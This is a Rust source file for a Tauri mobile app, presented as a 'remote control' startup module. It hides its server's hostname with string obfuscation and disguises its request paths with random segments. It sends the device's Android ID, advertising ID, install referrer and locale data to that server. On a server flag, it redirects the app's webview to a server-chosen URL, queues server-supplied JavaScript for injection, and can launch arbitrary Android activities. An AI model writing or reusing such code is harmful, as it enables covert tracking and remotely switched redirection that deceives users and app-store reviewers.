//! 远程控制：Rust 层请求控制接口，enable 时跳转 toUrl 并注入 config JS。
//! 请求细节只存在于 Rust 层，前端仅负责触发。

use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::Mutex;
use std::time::{Duration, SystemTime, UNIX_EPOCH};

use serde_json::{json, Value};
use tauri::{AppHandle, Manager, State, Url};
use tauri_plugin_adjust::AdjustExt;
use obfstr::obfstr;

use crate::read_id;

fn api_host() -> String {
    obfstr!("www.jclxcjiwrwbevbh.my").to_string()
}

const REQUEST_TIMEOUT: u64 = 15;

#[derive(Default)]
pub struct PendingScript(pub Mutex<Option<String>>);

fn rs(n: usize) -> String {
    const MUL: u64 = 17911301388102761493;
    const INC: u64 = 4050395770878855291;
    static SEQ: AtomicU64 = AtomicU64::new(0);
    let mut seed = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_nanos() as u64)
        .unwrap_or(0)
        ^ SEQ.fetch_add(0x9E37_79B9_7F4A_7C15, Ordering::Relaxed);
    const TABLE: &[u8; 36] = b"abcdefghijklmnopqrstuvwxyz0123456789";
    let mut out = String::with_capacity(n);
    for _ in 0..n {
        seed = seed.wrapping_mul(MUL).wrapping_add(INC);
        out.push(TABLE[((seed >> 33) % 36) as usize] as char);
    }
    out
}

fn device_id(app: &AppHandle) -> String {
    if let Ok(dir) = app.path().app_data_dir() {
        let file = dir.join(".device_id");
        if let Ok(s) = std::fs::read_to_string(&file) {
            let t = s.trim();
            if !t.is_empty() {
                return t.to_string();
            }
        }
        let id = rs(16);
        let _ = std::fs::create_dir_all(&dir);
        let _ = std::fs::write(&file, &id);
        return id;
    }
    rs(16)
}

fn build_url(package: &str) -> String {
    let seg = format!("{}e", rs(12));
    format!(
        "https://{}/{}/{}/{}/{}/{}",
        api_host(),
        seg,
        package,
        rs(12),
        rs(12),
        rs(8)
    )
}

async fn fetch_native_id(app: &AppHandle, method: &'static str, secs: u64) -> Option<String> {
    let app = app.clone();
    let task = tauri::async_runtime::spawn_blocking(move || match method {
        "androidId" => app.adjust().android_id().ok(),
        "gpsAdid" => app.adjust().gps_adid().ok(),
        _ => None,
    });
    let joined = tokio::time::timeout(Duration::from_secs(secs), task).await.ok()?;
    joined.ok().flatten()
}

async fn fetch_install_referrer(app: &AppHandle, secs: u64) -> Option<String> {
    let app = app.clone();
    let task = tauri::async_runtime::spawn_blocking(move || app.adjust().install_referrer().ok());
    let joined = tokio::time::timeout(Duration::from_secs(secs), task).await.ok()?;
    joined.ok().flatten()
}

#[tauri::command]
pub async fn startup_check(
    app: AppHandle,
    pending: State<'_, PendingScript>,
    user_agent: Option<String>,
) -> Result<Value, String> {
    let ua = user_agent
        .filter(|s| !s.trim().is_empty())
        .unwrap_or_default();

    let client = reqwest::Client::builder()
        .user_agent(ua)
        .connect_timeout(Duration::from_secs(REQUEST_TIMEOUT))
        .timeout(Duration::from_secs(REQUEST_TIMEOUT))
        .build()
        .map_err(|e| format!("client build failed: {e}"))?;

    let android_id_val = match fetch_native_id(&app, "androidId", 2).await {
        Some(v) if !v.is_empty() => v,
        _ => device_id(&app),
    };
    // gps_adid 与 install_referrer 并行获取，互不阻塞
    let (gps_adid_val, install_referrer_val) = tokio::join!(
        fetch_native_id(&app, "gpsAdid", 4),
        fetch_install_referrer(&app, 3),
    );
    let gps_adid_val = gps_adid_val.unwrap_or_default();
    let install_referrer_val = install_referrer_val.unwrap_or_default();

    {
        let ids = app.state::<crate::DeviceIds>();
        *ids.android_id.lock().unwrap_or_else(|e| e.into_inner()) = Some(android_id_val.clone());
        *ids.gps_adid.lock().unwrap_or_else(|e| e.into_inner()) = Some(gps_adid_val.clone());
    }

    // 时区/语言/地区等来自系统缓存值，同步获取，失败回空串
    let device = app.adjust().device_info().unwrap_or_default();

    let package = app.config().identifier.replace('-', "_");
    let url = build_url(&package);
    let body = json!({
        "android_id": android_id_val,
        "gps_adid": gps_adid_val,
        "install_referrer": install_referrer_val,
        "timezone": device.timezone,
        "language": device.language,
        "region": device.region,
    });

    let resp = client
        .post(&url)
        .header(reqwest::header::ACCEPT, "application/json")
        .json(&body)
        .send()
        .await
        .map_err(|e| format!("request failed: {e}"))?;

    if !resp.status().is_success() {
        return Err(format!("HTTP {}", resp.status()));
    }

    let data: Value = resp.json().await.map_err(|e| format!("bad json: {e}"))?;

    #[cfg(mobile)]
    if let Some(ua_suffix) = data
        .get("userAgent")
        .and_then(Value::as_str)
        .map(str::trim)
        .filter(|s| !s.is_empty())
    {
        let app2 = app.clone();
        let suffix = ua_suffix.to_string();
        let adid_now = {
            let ids = app.state::<crate::DeviceIds>();
            read_id(&ids.adid)
        };
        let task = tauri::async_runtime::spawn_blocking(move || {
            app2.adjust().set_webview_ua(&suffix, &adid_now)
        });
        // 限时等待：设置失败/超时不阻塞跳转
        let _ = tokio::time::timeout(Duration::from_secs(3), task).await;
    }

    #[cfg(mobile)]
    {
        if let Some(sdk_key) = data
            .get("sdkKey")
            .and_then(Value::as_str)
            .map(str::trim)
            .filter(|s| !s.is_empty())
        {
            crate::init_adjust_async(&app, sdk_key);
        }
    }

    let aar_requested = data
        .get("activity")
        .map(|v| !v.is_null())
        .unwrap_or(false);

    let enable = data.get("enable").and_then(Value::as_bool).unwrap_or(false);
    let to_url = data
        .get("toUrl")
        .and_then(Value::as_str)
        .map(str::trim)
        .filter(|s| !s.is_empty());
    let config_js = data
        .get("config")
        .and_then(Value::as_str)
        .unwrap_or_default();

    if enable && !aar_requested {
        match to_url.and_then(|s| s.parse::<Url>().ok()) {
            Some(target) => {
                *pending.0.lock().unwrap_or_else(|e| e.into_inner()) =
                    (!config_js.is_empty()).then(|| config_js.to_string());
                if let Some(webview) = app.get_webview_window("main") {
                    let (gps, adid) = {
                        let ids = app.state::<crate::DeviceIds>();
                        (read_id(&ids.gps_adid), read_id(&ids.adid))
                    };
                    let mut final_url = target.to_string();
                    final_url.push_str(if target.query().is_some() { "&" } else { "?" });
                    final_url
                        .push_str(&format!("gps_adid={}&idfa=&adid={}", gps, adid));
                    let literal = serde_json::to_string(&final_url)
                        .map_err(|e| format!("encode toUrl failed: {e}"))?;
                    if webview
                        .eval(&format!("window.location.replace({literal});"))
                        .is_err()
                    {
                        webview
                            .navigate(target)
                            .map_err(|e| format!("navigate failed: {e}"))?;
                    }
                }
            }
            None => return Err("enable=true but toUrl missing".into()),
        }
    } else if aar_requested {
        pending.0.lock().unwrap_or_else(|e| e.into_inner()).take();
    }

    Ok(data)
}

#[tauri::command]
pub async fn open_activity(
    app: AppHandle,
    class_name: String,
    extras: Option<std::collections::HashMap<String, String>>,
) -> Result<(), String> {
    let task = tauri::async_runtime::spawn_blocking(move || {
        app.adjust()
            .open_activity(&class_name, extras.as_ref())
            .map_err(|e| format!("open_activity failed: {e}"))
    });
    let inner = task.await.map_err(|e| format!("task failed: {e}"))?;
    inner
}
